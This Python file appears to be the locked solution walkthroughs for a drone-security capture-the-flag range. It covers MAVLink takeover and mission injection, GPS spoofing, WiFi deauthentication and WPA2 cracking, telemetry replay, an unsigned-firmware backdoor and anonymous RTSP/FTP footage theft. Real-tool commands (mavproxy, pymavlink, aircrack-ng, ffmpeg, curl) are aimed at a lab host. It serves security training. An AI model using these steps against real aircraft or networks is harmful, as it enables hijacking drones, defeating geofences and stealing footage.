"""Per-challenge solution walkthroughs, served only once the walkthrough has
been unlocked by submitting the assembled combined flag.

These are kept out of the normal API, and out of the published docs, so a student
cannot read them without solving the range and submitting the flag. The solve
paths are exercised by tests/test_solve_paths.py; where a value is randomised each
run (WiFi SSID, the sniffed token) the step says to take it from the aircraft
instead of hard-coding it.
"""

SOLUTIONS = {
    "mavlink_beginner": {
        "title": "Open Skies",
        "idea": "The link never authenticates, so a ground-station takeover is the "
                "whole attack: get on the link, arm, pick a guided mode, fly it.",
        "steps": [
            "connect mavlink",
            "arm",
            "set_mode GUIDED",
            "goto 37.6240 -122.3785 40   (any point inside the geofence)",
        ],
    },
    "mavlink_intermediate": {
        "title": "Mission Injection",
        "idea": "Arming needs a token, but telemetry leaks it in the clear. Sniff "
                "it, authenticate, then upload a mission waypoint — the mission "
                "endpoint is not geofence-checked the way direct navigation is.",
        "steps": [
            "mavlink sniff                         (reveals the session token)",
            "connect mavlink --token <token>       (paste the token you sniffed)",
            "arm",
            "set_mode GUIDED",
            "mission inject 37.6600 -122.3300 40   (a point well outside the fence)",
        ],
    },
    "gps_beginner": {
        "title": "Ghost Location",
        "idea": "The autopilot trusts the GPS fix with no sanity check. Feed it a "
                "believed position more than 50 m from the real one.",
        "steps": [
            "gps spoof 37.6250 -122.3800   (~230 m from home — well over the 50 m bar)",
        ],
    },
    "gps_intermediate": {
        "title": "Slow Drift",
        "idea": "A single big jump trips the jump-detection alarm. Walk the believed "
                "position across in small steps that each stay under the per-step "
                "threshold, until the cumulative drift passes 100 m.",
        "steps": [
            "gps drift 37.6250 -122.3800   (repeat — each call nudges it a little)",
            "...keep repeating until cumulative drift > 100 m without the alarm firing",
        ],
    },
    "wifi_beginner": {
        "title": "Open Rogue AP",
        "idea": "The control network is open. Knock the real operator off, then join "
                "with your own controller.",
        "steps": [
            "wifi scan                       (note the SSID it prints — it changes each run)",
            "wifi deauth operator-01",
            "wifi connect --ssid <that SSID>",
        ],
    },
    "wifi_intermediate": {
        "title": "Crack & Connect",
        "idea": "The network is WPA2. Force a reconnect to capture the handshake, "
                "crack it offline against the wordlist, then join with the recovered "
                "passphrase.",
        "steps": [
            "wifi scan                       (note the SSID — it changes each run)",
            "wifi deauth operator-01         (forces the operator to reconnect)",
            "wifi capture handshake",
            "wifi crack --wordlist common",
            "wifi connect --ssid <that SSID> --psk <recovered password>",
        ],
    },
    "telemetry_beginner": {
        "title": "Replay Blindfold",
        "idea": "Capture a healthy 'safe altitude' packet early, then replay it to "
                "the operator feed while the real aircraft is actually critically low "
                "— the operator sees a safe number that is no longer true.",
        "steps": [
            "capture packet altitude          (do this while the altitude is still healthy)",
            "...wait until the real altitude drops below 10 m...",
            "replay packet 1",
        ],
    },
    "firmware_intermediate": {
        "title": "Unsigned Update Backdoor",
        "idea": "The updater does not verify signatures. Push a modified image that "
                "adds a backdoor command, then use it to switch off the geofence and "
                "fly past it.",
        "steps": [
            "firmware check",
            "firmware push 1.0.0-evil --unsigned --backdoor",
            "backdoor bypass_geofence",
            "goto 38.0 -123.0 40             (a point that used to be outside the fence)",
        ],
    },
    "camera_rtsp": {
        "title": "Open Lens",
        "idea": "The payload camera streams over RTSP with no authentication. The "
                "flag fragment is burned into the video itself, so you must watch "
                "or record the live feed to read it \u2014 it is never shown on the "
                "dashboard.",
        "steps": [
            "rtsp scan",
            "rtsp open",
            "rtsp record",
            "# then open the recording (or watch live) and read the FLAG from the footage",
        ],
    },
    "camera_ftp": {
        "title": "Loose Footage",
        "idea": "Onboard storage is shared over FTP with anonymous login enabled. "
                "Log in with no password, list the files, and pull the recorded "
                "footage down.",
        "steps": [
            "ftp scan",
            "ftp login",
            "ftp list",
            "ftp get flight_2024-11-03.mp4",
        ],
    },
}


# Real-tool method for the challenges you can earn against the Free World's live
# MAVLink endpoint / served handshake (challenges 1-4 and 6). Point the tool at
# the Free World (`use world` / the big screen) and the flag is awarded.
REAL_TOOLS = {
    "mavlink_beginner": [
        "mavproxy.py --master=tcp:HOST:5760",
        "  arm throttle",
        "  mode guided",
        "  takeoff 25",
    ],
    "mavlink_intermediate": [
        "# over MAVLink, upload a mission waypoint outside the fence (no geofence check):",
        "python3 -c \"from pymavlink import mavutil as u; m=u.mavlink_connection('tcp:HOST:5760');"
        " m.wait_heartbeat(); m.mav.mission_count_send(m.target_system,m.target_component,1)\"",
        "# then send one MISSION_ITEM_INT well outside 150 m (QGroundControl's Plan view works too)",
    ],
    "gps_beginner": [
        "# a single GPS_INPUT more than 50 m away:",
        "m.mav.gps_input_send(0,0,0,0,0,3,int(37.6250*1e7),int(-122.3800*1e7),30,1,1,0,0,0,0,0,0,12)",
    ],
    "gps_intermediate": [
        "# walk the believed position past 100 m with repeated GPS_INPUT steps",
        "# (each a small nudge from the last) until the gap exceeds 100 m",
    ],
    "wifi_intermediate": [
        "curl -s http://HOST:5000/range/DroneNet_7301.cap -o hs.cap",
        "curl -s http://HOST:5000/range/wordlist.txt -o words.txt",
        "aircrack-ng -w words.txt hs.cap      # -> KEY FOUND! [ flyhigh1 ]",
        "# then, on the big screen's drone:  wifi connect --ssid <scanned> --psk flyhigh1",
    ],
    "camera_rtsp": [
        "ffplay rtsp://HOST:8554/drone                              # watch the live feed",
        "ffmpeg -rtsp_transport tcp -i rtsp://HOST:8554/drone -t 10 -c copy loot.mp4   # record it",
        "# (VLC also works: vlc rtsp://HOST:8554/drone)",
    ],
    "camera_ftp": [
        "curl ftp://HOST:2121/flight_2024-11-03.mp4 -o loot.mp4     # anonymous download",
        "# or an interactive client:",
        "ftp HOST 2121        # user: anonymous  (no password)  ->  ls  ->  get flight_2024-11-03.mp4",
    ],
}


def for_display(order):
    """Solutions in the given scenario order, ready for the API."""
    out = []
    for sid in order:
        s = SOLUTIONS.get(sid)
        if s:
            out.append({"id": sid, "title": s["title"], "idea": s["idea"],
                        "steps": s["steps"], "real": REAL_TOOLS.get(sid)})
    return out
